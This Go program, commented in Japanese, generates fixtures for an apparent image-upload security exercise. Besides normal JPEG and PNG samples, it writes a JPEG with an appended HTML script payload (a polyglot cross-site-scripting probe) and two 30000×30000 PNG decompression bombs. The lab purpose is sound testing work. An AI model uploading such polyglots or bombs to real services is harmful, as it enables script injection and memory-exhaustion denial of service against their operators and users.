// day55 の実験で使う画像を作る（標準ライブラリだけ）。out/ に書き出す
//
//	photo.jpg  … 4000×3000 の JPEG（模様つき）
//	photo.png  … 同じ絵を 1200×900 で PNG
//	polyglot.jpg … 小さな正しい JPEG の後ろに HTML をつないだ物（ステップ2）
//	bomb-gray.png・bomb-rgba.png … 30000×30000 の真っ黒な PNG（デコード爆弾。ステップ3）
package main

import (
	"bytes"
	"compress/zlib"
	"encoding/binary"
	"hash/crc32"
	"image"
	"image/color"
	"image/jpeg"
	"image/png"
	"math"
	"os"
	"path/filepath"
)

func picture(w, h int) *image.RGBA {
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for y := range h {
		for x := range w {
			v := math.Sin(float64(x)/37) * math.Cos(float64(y)/23)
			img.Set(x, y, color.RGBA{uint8(x * 255 / w), uint8(y * 255 / h), uint8(128 + 127*v), 255})
		}
	}
	return img
}

func write(name string, b []byte) {
	if err := os.WriteFile(filepath.Join("out", name), b, 0o644); err != nil {
		panic(err)
	}
}

func main() {
	os.MkdirAll("out", 0o755)
	var b bytes.Buffer
	jpeg.Encode(&b, picture(4000, 3000), &jpeg.Options{Quality: 90})
	write("photo.jpg", b.Bytes())

	b.Reset()
	png.Encode(&b, picture(1200, 900))
	write("photo.png", b.Bytes())

	b.Reset()
	jpeg.Encode(&b, picture(64, 48), nil)
	b.WriteString("<html><script>alert(document.domain)</script></html>")
	write("polyglot.jpg", b.Bytes())

	bomb("bomb-gray.png", 30000, 30000, false)
	bomb("bomb-rgba.png", 30000, 30000, true)
}

// bomb は、w×h の真っ黒な PNG を、絵をメモリに持たずに書く（行ごとに zlib に流す）。展開すると w×h×bpp バイト（ステップ3）
func bomb(name string, w, h int, rgba bool) {
	f, err := os.Create(filepath.Join("out", name))
	if err != nil {
		panic(err)
	}
	defer f.Close()
	chunk := func(typ string, data []byte) {
		var n [4]byte
		binary.BigEndian.PutUint32(n[:], uint32(len(data)))
		f.Write(n[:])
		c := crc32.NewIEEE()
		c.Write([]byte(typ))
		c.Write(data)
		f.Write([]byte(typ))
		f.Write(data)
		binary.BigEndian.PutUint32(n[:], c.Sum32())
		f.Write(n[:])
	}
	f.Write([]byte("\x89PNG\r\n\x1a\n"))
	ihdr := make([]byte, 13)
	binary.BigEndian.PutUint32(ihdr[0:], uint32(w))
	binary.BigEndian.PutUint32(ihdr[4:], uint32(h))
	ihdr[8], ihdr[9] = 8, 0 // 8 ビット、灰色
	bpp := 1
	if rgba {
		ihdr[9], bpp = 6, 4
	}
	chunk("IHDR", ihdr)
	var idat bytes.Buffer
	z, _ := zlib.NewWriterLevel(&idat, zlib.BestCompression)
	row := make([]byte, 1+w*bpp) // 先頭はフィルターの種類（0 = なし）
	for range h {
		z.Write(row)
	}
	z.Close()
	chunk("IDAT", idat.Bytes())
	chunk("IEND", nil)
}
